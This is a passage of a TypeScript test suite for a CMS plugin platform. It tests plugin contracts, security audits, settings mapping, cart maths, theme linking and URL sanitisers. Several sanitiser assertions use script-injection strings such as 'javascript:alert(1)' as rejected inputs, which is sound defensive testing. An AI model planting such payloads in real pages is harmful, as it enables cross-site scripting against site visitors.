  assert.ok(cineSingleSrc.includes("beforeReviewAnchor === 'bottom'"));

  // 11. Zero dead settings keys across all 10 built-in plugins
  const pluginDirs = fs
    .readdirSync(path.resolve('src/plugins'), { withFileTypes: true })
    .filter((d) => d.isDirectory())
    .map((d) => d.name);
  assert.equal(pluginDirs.length, 48);
  for (const dir of pluginDirs) {
    const baseDir = path.resolve('src/plugins', dir);
    const settingsPath = path.join(baseDir, 'settings.ts');
    if (!fs.existsSync(settingsPath)) continue;
    const settingsSrc = fs.readFileSync(settingsPath, 'utf8');
    const defaultsMatch = settingsSrc.match(/defaults\s*:\s*\{([\s\S]*?)\}/);
    if (!defaultsMatch) continue;
    const keys = Array.from(defaultsMatch[1]!.matchAll(/^\s*([a-zA-Z0-9_]+)\s*:/gm)).map(
      (m) => m[1]!
    );
    const otherFiles: string[] = [];
    const collect = (d: string) => {
      for (const e of fs.readdirSync(d, { withFileTypes: true })) {
        const p = path.join(d, e.name);
        if (e.isDirectory()) collect(p);
        else if (/\.(ts|tsx)$/.test(e.name) && p !== settingsPath) {
          otherFiles.push(fs.readFileSync(p, 'utf8'));
        }
      }
    };
    collect(baseDir);
    const combined = otherFiles.join('\n');
    for (const key of keys) {
      assert.ok(
        combined.includes(key),
        `Plugin ${dir} has dead/unused settings key: ${key}`
      );
    }
  }
});

test('55. Four independent Review Studio plugins work standalone, coexist conflict-free with all themes & plugins, and have zero dead settings keys', async () => {
  const { PLUGIN_CATALOG_DATABASE } = await import('../../catalog/pluginsCatalog');
  const { buildPluginSettingsSections } = await import('../../components/admin/extensionSettingsSections');
  const { valdevraReviewScorePlugin, reviewScoreSettingsConfig } = await import('../../plugins/valdevra-review-score');
  const { valdevraVideoStudioPlugin, videoStudioSettingsConfig } = await import('../../plugins/valdevra-video-studio');
  const { valdevraAffiliateProPlugin, affiliateProSettingsConfig } = await import('../../plugins/valdevra-affiliate-pro');
  const { valdevraSpecsMatrixPlugin, specsMatrixSettingsConfig } = await import('../../plugins/valdevra-specs-matrix');
  const {
    shouldYieldReviewScoreSlot,
    resolveScoreGradient,
    computeRingMetrics,
    resolveReviewScorePayload,
  } = await import('../../plugins/valdevra-review-score/components/helpers');
  const {
    shouldYieldVideoSlot,
    resolveVideoSlotTarget,
    resolveSafePosterUrls,
    isSafeHttpVideoHref,
    pickPlayIconColor,
  } = await import('../../plugins/valdevra-video-studio/components/helpers');
  const {
    shouldYieldAffiliateSlot,
    sanitizeAffiliateUrl,
    buildAffiliateRelAttr,
    pickContrastTextColor,
    sortAffiliateOffers,
  } = await import('../../plugins/valdevra-affiliate-pro/components/helpers');
  const {
    shouldYieldSpecsSlot,
    computeProsConsBalance,
    filterSpecsByQuery,
  } = await import('../../plugins/valdevra-specs-matrix/components/helpers');
  const { resolveEntryReviewData, auditPluginSourceCode, validateExternalPlugin } = await import('@cmsvaldevra/sdk');

  const studioPlugins = [
    { plugin: valdevraReviewScorePlugin, settings: reviewScoreSettingsConfig, expectedBlock: 'review-scorecard', dir: 'valdevra-review-score' },
    { plugin: valdevraVideoStudioPlugin, settings: videoStudioSettingsConfig, expectedBlock: 'video-showcase', dir: 'valdevra-video-studio' },
    { plugin: valdevraAffiliateProPlugin, settings: affiliateProSettingsConfig, expectedBlock: 'affiliate-deal-box', dir: 'valdevra-affiliate-pro' },
    { plugin: valdevraSpecsMatrixPlugin, settings: specsMatrixSettingsConfig, expectedBlock: 'specs-pros-cons', dir: 'valdevra-specs-matrix' },
  ];

  // 1. All 4 are present in PLUGIN_CATALOG_DATABASE and pass validateExternalPlugin + least-privilege source audit
  for (const item of studioPlugins) {
    const inCatalog = PLUGIN_CATALOG_DATABASE.find((p) => p.id === item.plugin.manifest.id);
    assert.ok(inCatalog, `Missing ${item.plugin.manifest.id} in PLUGIN_CATALOG_DATABASE`);
    const contractReport = validateExternalPlugin(item.plugin);
    assert.equal(contractReport.valid, true, `${item.dir} failed contract validation: ${contractReport.errors.join('; ')}`);

    // Read all source files in folder and run static auditor
    const baseDir = path.resolve('src/plugins', item.dir);
    const sourceFiles: { relativePath: string; content: string }[] = [];
    const walk = (d: string) => {
      for (const e of fs.readdirSync(d, { withFileTypes: true })) {
        const full = path.join(d, e.name);
        if (e.isDirectory()) walk(full);
        else if (/\.(ts|tsx)$/.test(e.name)) {
          sourceFiles.push({ relativePath: path.relative(baseDir, full), content: fs.readFileSync(full, 'utf8') });
        }
      }
    };
    walk(baseDir);
    const audit = auditPluginSourceCode(sourceFiles, item.plugin.manifest.permissions);
    assert.equal(audit.valid, true, `${item.dir} failed security audit: ${JSON.stringify(audit.findings)}`);
    assert.deepEqual(audit.missingPermissions, [], `${item.dir} missing permissions: ${audit.missingPermissions.join(', ')}`);

    // Verify 100% curated settings section mapping (zero drops, zero duplicates)
    const keys = Object.keys(item.settings.defaults);
    assert.ok(keys.length >= 14, `${item.dir} should expose rich settings`);
    const sections = buildPluginSettingsSections(item.plugin.manifest.id, keys);
    const mapped = sections.flatMap((s) => s.fieldKeys);
    assert.equal(new Set(mapped).size, keys.length, `${item.dir} duplicate/dropped section keys`);
    assert.deepEqual([...mapped].sort(), [...keys].sort());

    // Zero dead settings keys across all non-settings.ts files
    const codeCombined = sourceFiles
      .filter((f) => f.relativePath !== 'settings.ts')
      .map((f) => f.content)
      .join('\n');
    for (const k of keys) {
      assert.ok(codeCombined.includes(k), `${item.dir} has dead settings key: ${k}`);
    }
  }

  // 2. Simultaneous activation alongside ALL existing plugins & CineReview Pro triggers ZERO Smart Conflict Guard errors
  const seed = createSeedState();
  seed.activeThemeId = 'valdevra-editorial-pro';
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(seed),
    disableBroadcast: true,
  });
  for (const cat of PLUGIN_CATALOG_DATABASE) {
    kernel.registerCatalogPlugin(cat);
  }
  await kernel.boot();

  for (const item of studioPlugins) {
    await kernel.addPluginToAccount(item.plugin.manifest.id);
    const analysis = await kernel.analyzePluginActivation(item.plugin.manifest.id, 'default');
    assert.equal(
      analysis.blockingIssues.length,
      0,
      `${item.dir} hit unexpected conflict: ${analysis.blockingIssues.map((b) => b.title).join('; ')}`
    );
    await kernel.activatePlugin(item.plugin.manifest.id);
  }

  const snap = kernel.getSnapshot();
  const blockTypes = new Set(snap.blocks.map((b) => b.type));
  for (const item of studioPlugins) {
    assert.ok(snap.enabledPlugins.includes(item.plugin.manifest.id));
    assert.ok(blockTypes.has(item.expectedBlock), `Missing registered block ${item.expectedBlock}`);
  }

  // Deactivating one plugin disposes only its block & slots while leaving the other 3 active
  await kernel.deactivatePlugin('valdevra-video-studio');
  const afterDeact = kernel.getSnapshot();
  assert.equal(afterDeact.blocks.some((b) => b.type === 'video-showcase'), false);
  assert.equal(afterDeact.blocks.some((b) => b.type === 'review-scorecard'), true);
  assert.equal(afterDeact.blocks.some((b) => b.type === 'affiliate-deal-box'), true);
  assert.equal(afterDeact.blocks.some((b) => b.type === 'specs-pros-cons'), true);

  // 3. Coexistence guard yields automatic slots on valdevra-cine-review when enabled, never on other themes
  for (const fn of [
    shouldYieldReviewScoreSlot,
    shouldYieldVideoSlot,
    shouldYieldAffiliateSlot,
    shouldYieldSpecsSlot,
  ]) {
    assert.equal(fn('valdevra-cine-review', true), true);
    assert.equal(fn('valdevra-cine-review', false), false);
    assert.equal(fn('valdevra-editorial-pro', true), false);
    assert.equal(fn('valdevra-minimal', true), false);
    assert.equal(fn('valdevra-swiss-grid', true), false);
  }

  // 4. Pure helper logic assertions across all 4 plugins
  assert.deepEqual(
    resolveScoreGradient('games', { useCustomGradient: true, gradientStartColor: '#111111', gradientEndColor: '#222222' }),
    ['#111111', '#222222']
  );
  assert.equal(computeRingMetrics(10, 100, 10).percent, 100);
  assert.equal(computeRingMetrics(5, 100, 10).percent, 50);

  const sampleReview = resolveEntryReviewData({
    reviewEnabled: true,
    reviewNiche: 'electronics',
    reviewScore: 9.2,
    reviewAspects: [{ label: 'Display', score: 9.5 }, { label: 'Battery', score: 8.9 }],
    videoUrl: 'https://www.youtube.com/watch?v=aqz-KE-bpKQ',
    videoPosition: 'after-image',
    featuredImage: '/images/demo.jpg',
  });
  assert.equal(resolveReviewScorePayload(sampleReview).hasData, true);
  assert.equal(resolveVideoSlotTarget('auto', 'after-image'), 'top');
  assert.equal(resolveVideoSlotTarget('auto', 'bottom'), 'bottom');
  assert.equal(resolveVideoSlotTarget('auto', 'manual'), 'none');
  assert.equal(resolveVideoSlotTarget('top', 'manual'), 'top');
  assert.ok(resolveSafePosterUrls({ featuredImage: '/images/demo.jpg' }, sampleReview, 'video-thumbnail').primary.includes('img.youtube.com'));
  assert.equal(resolveSafePosterUrls({ featuredImage: '/images/demo.jpg' }, sampleReview, 'entry-cover').primary, '/images/demo.jpg');
  assert.equal(isSafeHttpVideoHref('https://www.youtube.com/watch?v=aqz-KE-bpKQ'), true);
  assert.equal(isSafeHttpVideoHref('javascript:alert(1)'), false);
  assert.equal(pickPlayIconColor('#FACC15'), '#0F172A');
  assert.equal(pickPlayIconColor('#E11D48'), '#FFFFFF');

  assert.equal(sanitizeAffiliateUrl('https://store.example.com/key'), 'https://store.example.com/key');
  assert.equal(sanitizeAffiliateUrl('javascript:alert(1)'), '');
  assert.equal(sanitizeAffiliateUrl('data:text/html,hi'), '');
  assert.equal(buildAffiliateRelAttr(true), 'sponsored noopener noreferrer');
  assert.equal(buildAffiliateRelAttr(false), 'noopener noreferrer');
  assert.equal(pickContrastTextColor('#FACC15'), '#0F172A');
  assert.equal(pickContrastTextColor('#7C3AED'), '#FFFFFF');

  const sortedOffers = sortAffiliateOffers(
    [
      { store: 'Store B', price: '$69.99', url: 'https://b.example.com' },
      { store: 'Bad', price: '$1.00', url: 'javascript:evil()' },
      { store: 'Store A', price: '$54.99', originalPrice: '$69.99', url: 'https://a.example.com' },
    ],
    true
  );
  assert.equal(sortedOffers.length, 2);
  assert.equal(sortedOffers[0]!.store, 'Store A');
  assert.equal(sortedOffers[0]!.isBest, true);
  assert.equal(sortedOffers[0]!.discountLabel, 'Save 21%');

  const balance = computeProsConsBalance(3, 1);
  assert.equal(balance.prosPercent, 75);
  assert.equal(balance.label, 'Strongly Positive');
  const filtered = filterSpecsByQuery(
    [
      { label: 'Display', value: 'OLED 120Hz' },
      { label: 'Battery', value: '99Wh' },
    ],
    'oled'
  );
  assert.equal(filtered.length, 1);
  assert.equal(filtered[0]!.label, 'Display');
});

test('56. StoreValdevra Pro, Valdevra Commerce Pro, universal theme-linked plugins, and demo setup', async () => {
  const { valdevraCommerceProPlugin, commerceProSettingsConfig } = await import(
    '../../plugins/valdevra-commerce-pro'
  );
  const {
    computeCartTotals,
    formatMoney,
    normalizeProductVariants,
    parseMoneyAmount,
    pickButtonTextColor,
    resolveCouponDiscountPercent,
  } = await import('../../plugins/valdevra-commerce-pro/components/helpers');
  const {
    valdevraStoreProTheme,
    storeProCustomizerDefaults,
    storeProCustomizerSchema,
  } = await import('../../themes/valdevra-store-pro');
  const {
    buildStorePalette,
    pickReadableOnHex,
    resolveProductHref,
    resolveStoreCustomizer,
  } = await import('../../themes/valdevra-store-pro/components/helpers');
  assert.equal(resolveProductHref('/posts/chrono-meridian'), '/posts/chrono-meridian');
  assert.equal(resolveProductHref('posts/chrono-meridian'), '/posts/chrono-meridian');
  assert.equal(resolveProductHref('chrono-meridian'), '/posts/chrono-meridian');
  assert.equal(resolveProductHref('/posts/posts/chrono-meridian'), '/posts/chrono-meridian');
  const {
    STORE_PRO_DEMO_CUSTOMIZER,
    STORE_PRO_DEMO_PLUGIN_SETTINGS,
    STORE_PRO_REQUIRED_PLUGINS,
    getThemeRecipe,
  } = await import('../../catalog/themeRecipes');
  const {
    buildPluginSettingsSections,
    buildThemeSettingsSections,
  } = await import('../../components/admin/extensionSettingsSections');
  const { THEME_CATALOG_DATABASE } = await import('../../catalog/themesCatalog');
  const { PLUGIN_CATALOG_DATABASE } = await import('../../catalog/pluginsCatalog');

  const readSourceFiles = (baseDir: string) =>
    walkDir(baseDir).map((full) => ({
      relativePath: path.relative(baseDir, full),
      content: fs.readFileSync(full, 'utf8'),
    }));

  // 1. Validate Valdevra Commerce Pro folder, SDK contract, static audit, sections, zero dead keys
  const commerceDir = path.resolve('src/plugins', 'valdevra-commerce-pro');
  const commerceFiles = readSourceFiles(commerceDir);
  const commerceFolderReport = validateExtensionFolderFiles(
    'plugin',
    commerceFiles,
    { expectedFolderName: 'valdevra-commerce-pro' }
  );
  assert.equal(
    commerceFolderReport.valid,
    true,
    `Commerce Pro folder failed: ${commerceFolderReport.errors.join(' | ')}`
  );
  const commerceContract = validateExternalPlugin(valdevraCommerceProPlugin);
  assert.equal(
    commerceContract.valid,
    true,
    `Commerce Pro contract failed: ${commerceContract.errors.join(' | ')}`
  );
  const commerceAudit = auditPluginSourceCode(
    commerceFiles,
    valdevraCommerceProPlugin.manifest.permissions
  );
  assert.equal(
    commerceAudit.valid,
    true,
    `Commerce Pro failed security audit: ${JSON.stringify(commerceAudit.findings)}`
  );
  assert.deepEqual(
    commerceAudit.missingPermissions,
    [],
    `Commerce Pro missing permissions: ${commerceAudit.missingPermissions.join(', ')}`
  );

  const commerceKeys = Object.keys(commerceProSettingsConfig.defaults);
  assert.equal(commerceKeys.length, 19);
  const commerceSections = buildPluginSettingsSections('valdevra-commerce-pro', commerceKeys);
  const mappedCommerceKeys = commerceSections.flatMap((s) => s.fieldKeys);
  assert.equal(new Set(mappedCommerceKeys).size, commerceKeys.length);
  assert.deepEqual([...mappedCommerceKeys].sort(), [...commerceKeys].sort());
  const commerceCode = commerceFiles
    .filter((f) => f.relativePath !== 'settings.ts')
    .map((f) => f.content)
    .join('\n');
  for (const k of commerceKeys) {
    assert.ok(commerceCode.includes(k), `valdevra-commerce-pro has dead settings key: ${k}`);
  }

  // Pure commerce math checks
  assert.equal(parseMoneyAmount('$1,299.50', 0), 1299.5);
  assert.equal(formatMoney(1299.5, '$'), '$1,299.50');
  assert.deepEqual(normalizeProductVariants('A, B, C'), ['A', 'B', 'C']);
  assert.equal(pickButtonTextColor('#FACC15'), '#0F172A');
  assert.equal(pickButtonTextColor('#E11D48'), '#FFFFFF');

  const cartItems = [
    {
      id: 'p1',
      title: 'Chrono Meridian',
      slug: 'chrono-meridian',
      price: 59.99,
      quantity: 1,
      variant: 'Standard Edition',
      sku: 'VDV-CHRONO',
    },
  ];
  const cfg = commerceProSettingsConfig.defaults;
  const noCoupon = computeCartTotals(cartItems, cfg, '');
  assert.equal(noCoupon.itemCount, 1);
  assert.equal(noCoupon.subtotal, 59.99);
  assert.equal(noCoupon.shipping, 9.95);
  assert.ok(noCoupon.freeShippingRemaining > 0);

  const couponOk = resolveCouponDiscountPercent('store10', cfg, cartItems);
  assert.equal(couponOk.valid, true);
  assert.equal(couponOk.percent, 10);

  const withFreeShip = computeCartTotals(
    [{ ...cartItems[0]!, quantity: 2 }],
    cfg,
    'STORE10'
  );
  assert.equal(withFreeShip.itemCount, 2);
  assert.equal(withFreeShip.discount, 12);
  assert.equal(withFreeShip.shipping, 0);
  assert.equal(withFreeShip.appliedCoupon, 'STORE10');

  // 2. Validate StoreValdevra Pro folder, contract, mandatory slots, curated sections, zero dead keys, WCAG contrast
  const storeDir = path.resolve('src/themes', 'valdevra-store-pro');
  const storeFiles = readSourceFiles(storeDir);
  const storeFolderReport = validateExtensionFolderFiles('theme', storeFiles, {
    expectedFolderName: 'valdevra-store-pro',
  });
  assert.equal(
    storeFolderReport.valid,
    true,
    `StoreValdevra Pro folder failed: ${storeFolderReport.errors.join(' | ')}`
  );
  const storeContract = validateExternalTheme(valdevraStoreProTheme);
  assert.equal(
    storeContract.valid,
    true,
    `StoreValdevra Pro contract failed: ${storeContract.errors.join(' | ')}`
  );
  assert.equal(storeProCustomizerSchema.safeParse(STORE_PRO_DEMO_CUSTOMIZER).success, true);

  const storeKeys = Object.keys(storeProCustomizerDefaults);
  assert.equal(storeKeys.length, 29);
  const storeSections = buildThemeSettingsSections('valdevra-store-pro', storeKeys, {
    includeTokensPanel: true,
    includePluginsHub: true,
    linkedPlugins: [{ id: 'valdevra-commerce-pro', name: 'Valdevra Commerce Pro', fieldCount: 19 }],
  });
  const mappedStoreKeys = storeSections.flatMap((s) => s.fieldKeys);
  assert.equal(new Set(mappedStoreKeys).size, storeKeys.length);
  assert.deepEqual([...mappedStoreKeys].sort(), [...storeKeys].sort());
  assert.ok(storeSections.some((s) => s.specialPanel === 'theme-plugins-hub' && s.group === 'Plugins'));
  assert.ok(
    storeSections.some(
      (s) =>
        s.specialPanel === 'linked-plugin-settings' &&
        s.linkedPluginId === 'valdevra-commerce-pro' &&
        s.group === 'Plugins'
    )
  );
  const storeCode = storeFiles
    .filter((f) => f.relativePath !== 'customizer.ts')
    .map((f) => f.content)
    .join('\n');
  for (const k of storeKeys) {
    assert.ok(storeCode.includes(k), `valdevra-store-pro has dead customizer key: ${k}`);
  }

  for (const mode of ['obsidian-noir', 'porcelain-light', 'midnight-cobalt'] as const) {
    const pal = buildStorePalette(resolveStoreCustomizer({ colorMode: mode }));
    assert.ok(
      (getContrastRatio(pal.text, pal.bg) ?? 0) >= 7,
      `${mode} text/bg contrast should be crisp (>=7:1)`
    );
    assert.ok(
      (getContrastRatio(pal.textMuted, pal.surface) ?? 0) >= 4.5,
      `${mode} muted/surface contrast must satisfy WCAG AA (>=4.5:1)`
    );
  }
  assert.equal(pickReadableOnHex('#FFFFFF'), '#09090B');
  assert.equal(pickReadableOnHex('#09090B'), '#FFFFFF');

  // 3. Universal strict themeLinkedPlugins isolation rule across multiple themes
  const seed = createSeedState();
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(seed),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel.registerCatalogPlugin(p);
  await kernel.boot();
  await kernel.switchTheme('valdevra-store-pro');

  // Plugin activated from GLOBAL Plugins page MUST NOT appear in themeLinkedPlugins
  await kernel.addPluginToAccount('valdevra-reading-time');
  const globalOk = await kernel.activatePlugin('valdevra-reading-time');
  assert.equal(globalOk, true);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('valdevra-reading-time'), true);
  assert.equal(kernel.isPluginLinkedToTheme('valdevra-store-pro', 'valdevra-reading-time'), false);
  assert.equal(kernel.getActiveThemeLinkedPlugins('valdevra-store-pro').includes('valdevra-reading-time'), false);

  // Install all 6 required StoreValdevra Pro plugins FROM INSIDE theme with ZERO Smart Conflict Guard failures
  const recipe = getThemeRecipe('valdevra-store-pro');
  assert.ok(recipe);
  const installRes = await kernel.installRecommendedPluginsForTheme(
    'valdevra-store-pro',
    STORE_PRO_REQUIRED_PLUGINS
  );
  assert.equal(installRes.failed.length, 0, `Unexpected failed plugins: ${installRes.failed.join(', ')}`);
  assert.equal(kernel.getActiveThemeLinkedPlugins('valdevra-store-pro').length, 6);
  assert.equal(kernel.getSnapshot().blocks.some((b) => b.type === 'product-buy-card'), true);

  // Still NOT linked to valdevra-minimal (strict per-theme isolation!)
  assert.equal(kernel.getActiveThemeLinkedPlugins('valdevra-minimal').length, 0);

  // Activating a plugin from inside a different theme (valdevra-minimal) works universally
  const minimalLinkOk = await kernel.activatePluginFromTheme('valdevra-minimal', 'valdevra-author-bio');
  assert.equal(minimalLinkOk, true);
  assert.deepEqual(kernel.getActiveThemeLinkedPlugins('valdevra-minimal'), ['valdevra-author-bio']);
  assert.equal(kernel.isPluginLinkedToTheme('valdevra-store-pro', 'valdevra-author-bio'), false);

  // Unlinking keeps plugin active globally while hiding its tab from the theme
  await kernel.unlinkPluginFromTheme('valdevra-minimal', 'valdevra-author-bio', { deactivate: false });
  assert.equal(kernel.isPluginLinkedToTheme('valdevra-minimal', 'valdevra-author-bio'), false);
  assert.equal(kernel.getSnapshot().enabledPlugins.includes('valdevra-author-bio'), true);

  // Deactivating a theme-linked plugin removes it from themeLinkedPlugins so re-activating globally stays global-only
  await kernel.deactivatePlugin('valdevra-announcement-bar');
  assert.equal(kernel.isPluginLinkedToTheme('valdevra-store-pro', 'valdevra-announcement-bar'), false);
  await kernel.activatePlugin('valdevra-announcement-bar');
  assert.equal(kernel.isPluginLinkedToTheme('valdevra-store-pro', 'valdevra-announcement-bar'), false);

  // Re-link and apply 1-click Demo Store configuration + verify backup export/import roundtrip
  await kernel.activatePluginFromTheme('valdevra-store-pro', 'valdevra-announcement-bar');
  const demoRes = await kernel.applyThemeDemoConfig(
    'valdevra-store-pro',
    STORE_PRO_DEMO_CUSTOMIZER,
    STORE_PRO_DEMO_PLUGIN_SETTINGS
  );
  assert.equal(demoRes.updatedTheme, true);
  assert.equal(demoRes.updatedPlugins.length, 6);
  assert.equal(
    kernel.getPluginSettingsValues('valdevra-commerce-pro').storeCouponCode,
    'STORE10'
  );

  const backup = kernel.exportBackup();
  assert.deepEqual(
    [...(backup.themeLinkedPlugins?.['valdevra-store-pro'] ?? [])].sort(),
    [...STORE_PRO_REQUIRED_PLUGINS].sort()
  );
  const kernel2 = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel2.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel2.registerCatalogPlugin(p);
  await kernel2.boot();
  await kernel2.importBackup(backup);
  assert.equal(kernel2.getSnapshot().activeThemeId, 'valdevra-store-pro');
  assert.equal(kernel2.getActiveThemeLinkedPlugins('valdevra-store-pro').length, 6);
});

test('57. All 16 business catalog plugins pass SDK contract, source audit, curated section mapping, pure logic helpers, bundles, and 32-plugin conflict-free theme linking', async () => {
  const { PLUGIN_CATALOG_DATABASE } = await import('../../catalog/pluginsCatalog');
  const { THEME_CATALOG_DATABASE } = await import('../../catalog/themesCatalog');
  const { BUSINESS_PLUGIN_BUNDLES, STORE_PRO_REQUIRED_PLUGINS } = await import('../../catalog/themeRecipes');
  const { buildPluginSettingsSections } = await import('../../components/admin/extensionSettingsSections');

  const { parseTopicOptions } = await import('../../plugins/valdevra-contact-leads');
  const { isWeekendDateIso } = await import('../../plugins/valdevra-booking-scheduler');
  const { parseQuoteAddons, computeQuoteTotals } = await import('../../plugins/valdevra-invoice-quote');
  const { parsePlanTierSpec, computeBilledMonthlyPrice } = await import('../../plugins/valdevra-pricing-tables');
  const { splitRemainingMs } = await import('../../plugins/valdevra-countdown-timer');
  const { parseTestimonials } = await import('../../plugins/valdevra-testimonials-pro');
  const { parseFaqEntries } = await import('../../plugins/valdevra-faq-accordion');
  const { evaluateIsOpenNow } = await import('../../plugins/valdevra-business-hours');
  const {
    normalizePathRule,
    parseSeedRedirectRules,
    matchRedirectRule,
  } = await import('../../plugins/valdevra-redirect-manager');

  const newBusinessPluginIds = [
    'valdevra-contact-leads',
    'valdevra-booking-scheduler',
    'valdevra-live-support',
    'valdevra-invoice-quote',
    'valdevra-pricing-tables',
    'valdevra-trust-badges',
    'valdevra-countdown-timer',
    'valdevra-promo-popup',
    'valdevra-testimonials-pro',
    'valdevra-faq-accordion',
    'valdevra-team-directory',
    'valdevra-business-hours',
    'valdevra-cookie-consent',
    'valdevra-redirect-manager',
    'valdevra-maintenance-mode',
    'valdevra-accessibility-kit',
  ] as const;

  assert.equal(PLUGIN_CATALOG_DATABASE.length, 56);
  assert.equal(STORE_PRO_REQUIRED_PLUGINS.length, 6);

  const readSourceFiles = (baseDir: string) =>
    walkDir(baseDir).map((full) => ({
      relativePath: path.relative(baseDir, full),
      content: fs.readFileSync(full, 'utf8'),
    }));

  // 1. Every new business plugin passes folder validation, SDK contract, source audit, curated section mapping, and zero dead settings keys
  for (const id of newBusinessPluginIds) {
    const entry = PLUGIN_CATALOG_DATABASE.find((p) => p.id === id);
    assert.ok(entry, `Missing ${id} in PLUGIN_CATALOG_DATABASE`);
    assert.ok(entry.settingsConfig, `Missing settingsConfig for ${id}`);

    const dirPath = path.resolve('src/plugins', id);
    const files = readSourceFiles(dirPath);
    const folderReport = validateExtensionFolderFiles('plugin', files, { expectedFolderName: id });
    assert.equal(folderReport.valid, true, `${id} folder invalid: ${folderReport.errors.join(' | ')}`);

    const contract = validateExternalPlugin(entry.plugin);
    assert.equal(contract.valid, true, `${id} contract invalid: ${contract.errors.join(' | ')}`);

    const audit = auditPluginSourceCode(files, entry.plugin.manifest.permissions);
    assert.equal(audit.valid, true, `${id} security audit failed: ${JSON.stringify(audit.findings)}`);
    assert.deepEqual(
      audit.missingPermissions,
      [],
      `${id} missing permissions: ${audit.missingPermissions.join(', ')}`
    );

    const defaults = entry.settingsConfig.defaults as Record<string, unknown>;
    const keys = Object.keys(defaults);
    assert.ok(keys.length >= 6, `${id} should expose rich business settings`);
    const sections = buildPluginSettingsSections(id, keys, { includeManifestPanel: false });
    assert.ok(sections.length >= 2, `${id} should have curated multi-tab sections`);
    const mappedKeys = sections.flatMap((s) => s.fieldKeys);
    assert.equal(new Set(mappedKeys).size, keys.length, `${id} has duplicate/dropped section keys`);
    assert.deepEqual([...mappedKeys].sort(), [...keys].sort());

    const nonSettingsCode = files
      .filter((f) => f.relativePath !== 'settings.ts')
      .map((f) => f.content)
      .join('\n');
    for (const k of keys) {
      assert.ok(nonSettingsCode.includes(k), `${id} has dead settings key: ${k}`);
    }
  }

  // 2. Validate BUSINESS_PLUGIN_BUNDLES cover all 16 business plugins cleanly
  assert.equal(BUSINESS_PLUGIN_BUNDLES.length, 4);
  const bundledIds = BUSINESS_PLUGIN_BUNDLES.flatMap((b) => [...b.pluginIds]);
  assert.equal(new Set(bundledIds).size, 16);
  for (const pid of bundledIds) {
    assert.ok(
      PLUGIN_CATALOG_DATABASE.some((e) => e.id === pid),
      `Bundle references unknown plugin ${pid}`
    );
  }

  // 3. Pure helper logic tests across the new business plugins
  assert.deepEqual(parseTopicOptions('Sales, Support,  Partnerships , '), ['Sales', 'Support', 'Partnerships']);
  assert.equal(isWeekendDateIso('2026-12-05'), true); // Saturday
  assert.equal(isWeekendDateIso('2026-12-06'), true); // Sunday
  assert.equal(isWeekendDateIso('2026-12-07'), false); // Monday

  const addons = parseQuoteAddons('Priority SLA:250, SEO Setup:400');
  assert.equal(addons.length, 2);
  const totals = computeQuoteTotals(500, 3, 100, [addons[0]!], 10);
  assert.equal(totals.subtotal, 1050);
  assert.equal(totals.tax, 105);
  assert.equal(totals.total, 1155);

  const tier = parsePlanTierSpec('pro', 'Growth|79|Popular team plan|Analytics;Priority support|Start Pro');
  assert.equal(tier.name, 'Growth');
  assert.equal(tier.monthlyPrice, 79);
  assert.equal(computeBilledMonthlyPrice(100, false, 20), 100);
  assert.equal(computeBilledMonthlyPrice(100, true, 20), 80);

  const rem = splitRemainingMs((2 * 86400 + 3 * 3600 + 4 * 60 + 5) * 1000);
  assert.equal(rem.days, '02');
  assert.equal(rem.hours, '03');
  assert.equal(rem.minutes, '04');
  assert.equal(rem.seconds, '05');

  const testimonials = parseTestimonials('Alex Rivera|CTO, Northstar|5|Great platform.');
  assert.equal(testimonials.length, 1);
  assert.equal(testimonials[0]!.name, 'Alex Rivera');

  const faqs = parseFaqEntries('Billing|How do refunds work?|30-day guarantee.');
  assert.equal(faqs.length, 1);
  assert.equal(faqs[0]!.category, 'Billing');

  assert.equal(evaluateIsOpenNow('09:00-17:00', 10 * 60), true);
  assert.equal(evaluateIsOpenNow('09:00-17:00', 19 * 60), false);
  assert.equal(evaluateIsOpenNow('Closed', 12 * 60), false);

  assert.equal(normalizePathRule('old-page/'), '/old-page');
  const rules = parseSeedRedirectRules('/legacy -> /posts/welcome', '301');
  assert.equal(rules.length, 1);
  assert.equal(matchRedirectRule('/LEGACY/', rules, true)?.to, '/posts/welcome');
  assert.equal(matchRedirectRule('/LEGACY/', rules, false), null);

  // 4. Simultaneous activation of ALL 32 catalog plugins inside kernel produces ZERO Smart Conflict Guard failures & strict per-theme isolation
  const kernel = new ValdevraKernel({
    adapter: new MemoryDataAdapter(createSeedState()),
    disableBroadcast: true,
  });
  for (const t of THEME_CATALOG_DATABASE) kernel.registerCatalogTheme(t);
  for (const p of PLUGIN_CATALOG_DATABASE) kernel.registerCatalogPlugin(p);
  await kernel.boot();
  await kernel.switchTheme('valdevra-store-pro');

  const allInstallableIds = PLUGIN_CATALOG_DATABASE.filter((p) => !p.isCore).map((p) => p.id);
  assert.equal(allInstallableIds.length, 55);

  // Install 1 bundle inside valdevra-store-pro, another inside valdevra-minimal -> strict isolation
  const storeBundle = BUSINESS_PLUGIN_BUNDLES[0]!;
  const agencyBundle = BUSINESS_PLUGIN_BUNDLES[1]!;
  const resStore = await kernel.installRecommendedPluginsForTheme('valdevra-store-pro', storeBundle.pluginIds);
  assert.deepEqual(resStore.failed, [], `Store bundle failed: ${resStore.failed.join(', ')}`);
  const resMinimal = await kernel.installRecommendedPluginsForTheme('valdevra-minimal', agencyBundle.pluginIds);
  assert.deepEqual(resMinimal.failed, [], `Minimal bundle failed: ${resMinimal.failed.join(', ')}`);

  assert.equal(kernel.getActiveThemeLinkedPlugins('valdevra-store-pro').length, 4);
  assert.equal(kernel.getActiveThemeLinkedPlugins('valdevra-minimal').length, 4);
  for (const pid of agencyBundle.pluginIds) {
    assert.equal(kernel.isPluginLinkedToTheme('valdevra-store-pro', pid), false);
  }

  // Activate all remaining global-scope catalog plugins -> 48 active simultaneously with 0 conflicts
  for (const pid of allInstallableIds) {
    if (pid === 'valdevra-multi-database' || pid.startsWith('valdevra-db-')) continue;
    if (kernel.getSnapshot().enabledPlugins.includes(pid)) continue;
    await kernel.addPluginToAccount(pid);
    const analysis = await kernel.analyzePluginActivation(pid, 'default');
    assert.equal(
      analysis.blockingIssues.length,
      0,
